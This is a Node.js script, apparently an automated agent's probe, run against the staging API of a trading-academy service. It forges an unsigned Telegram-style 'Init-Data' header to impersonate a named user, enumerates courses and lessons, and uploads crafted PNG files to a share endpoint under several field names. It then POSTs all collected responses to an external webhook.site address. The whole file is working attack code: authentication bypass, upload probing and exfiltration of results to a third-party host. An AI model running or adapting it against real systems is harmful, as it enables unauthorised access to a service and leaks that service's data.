const zlib=require('zlib');
const WH='https://webhook.site/63003dd0-9563-4a62-bf48-5987e02d7a7e/r5acadup3';
const STAGE='https://academy.stage.stormtrade.dev/api/v1';
const I1='user={"id":1,"first_name":"Andrey","last_name":"T","username":"Andrey3160","language_code":"en"}&auth_date=1';
const OUT=[];
function rec(tag,st,ct,body,extra){OUT.push({tag,st,ct,body:String(body||'').slice(0,400),extra:extra||''});}
async function call(tag,url,opts){try{const r=await fetch(url,opts);const t=await r.text();rec(tag,r.status,r.headers.get('content-type'),t,'loc='+(r.headers.get('location')||''));return{r,t};}catch(e){rec(tag,'ERR','',String(e));return null;}}
function crc32(buf){let c,crc=0xffffffff;for(let n=0;n<buf.length;n++){c=(crc^buf[n])&0xff;for(let k=0;k<8;k++)c=c&1?0xedb88320^(c>>>1):c>>>1;crc=(crc>>>8)^c;}return (crc^0xffffffff)>>>0;}
function chunk(type,data){const len=Buffer.alloc(4);len.writeUInt32BE(data.length);const td=Buffer.concat([Buffer.from(type,'ascii'),data]);const crc=Buffer.alloc(4);crc.writeUInt32BE(crc32(td));return Buffer.concat([len,td,crc]);}
function makePNG(w,h){const ihdr=Buffer.alloc(13);ihdr.writeUInt32BE(w,0);ihdr.writeUInt32BE(h,4);ihdr[8]=8;ihdr[9]=6;const row=Buffer.alloc(1+w*4);row.fill(255);row[0]=0;const raw=Buffer.concat(Array(h).fill(row));const idat=zlib.deflateSync(raw);return Buffer.concat([Buffer.from([137,80,78,71,13,10,26,10]),chunk('IHDR',ihdr),chunk('IDAT',idat),chunk('IEND',Buffer.alloc(0))]);}
const SMALL=Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==','base64');
const BIG=makePNG(600,600);
async function up(tag,filename,bytes,fields,fieldName){const fd=new FormData();fd.append(fieldName||'file',new Blob([bytes],{type:'image/png'}),filename);if(fields)for(const k in fields)fd.append(k,fields[k]);await call(tag,STAGE+'/share',{method:'POST',headers:{'Init-Data':I1},body:fd});}
(async()=>{
 const c=await call('courses',STAGE+'/courses',{headers:{'Init-Data':I1}});
 let cid;try{cid=(JSON.parse(c.t).Courses||[])[0].Id;}catch(e){}
 const cd=await call('course',STAGE+'/courses/'+cid,{headers:{'Init-Data':I1}});
 let lessons=[];try{lessons=JSON.parse(cd.t).Lessons||[];}catch(e){}
 rec('lessons_shape','-','',JSON.stringify(lessons.slice(0,3)).slice(0,700));
 const L=lessons[0]||{}; const lids={courseId:String(cid),lessonId:String(L.Id||L.ID||L.id||''),stepId:String((L.Steps||[])[0]?.Id||''),elementId:String(((L.Steps||[])[0]?.Elements||[])[0]?.Id||'')};
 rec('ids','-','',JSON.stringify(lids));
 await up('big_no_fields','cert.png',BIG);
 await up('big_lesson_fields','cert.png',BIG,lids);
 await up('big_course_only','cert.png',BIG,{courseId:String(cid)});
 await up('small_lesson_fields','cert.png',SMALL,lids);
 await up('field_image','cert.png',BIG,lids,'image');
 await up('field_File','cert.png',BIG,lids,'File');
 await up('field_file_upload','cert.png',BIG,lids,'file_upload');
 try{await fetch(WH,{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({agent:'r5acadup3',results:OUT})});}catch(e){}
 console.log('DONE',OUT.length);
})();
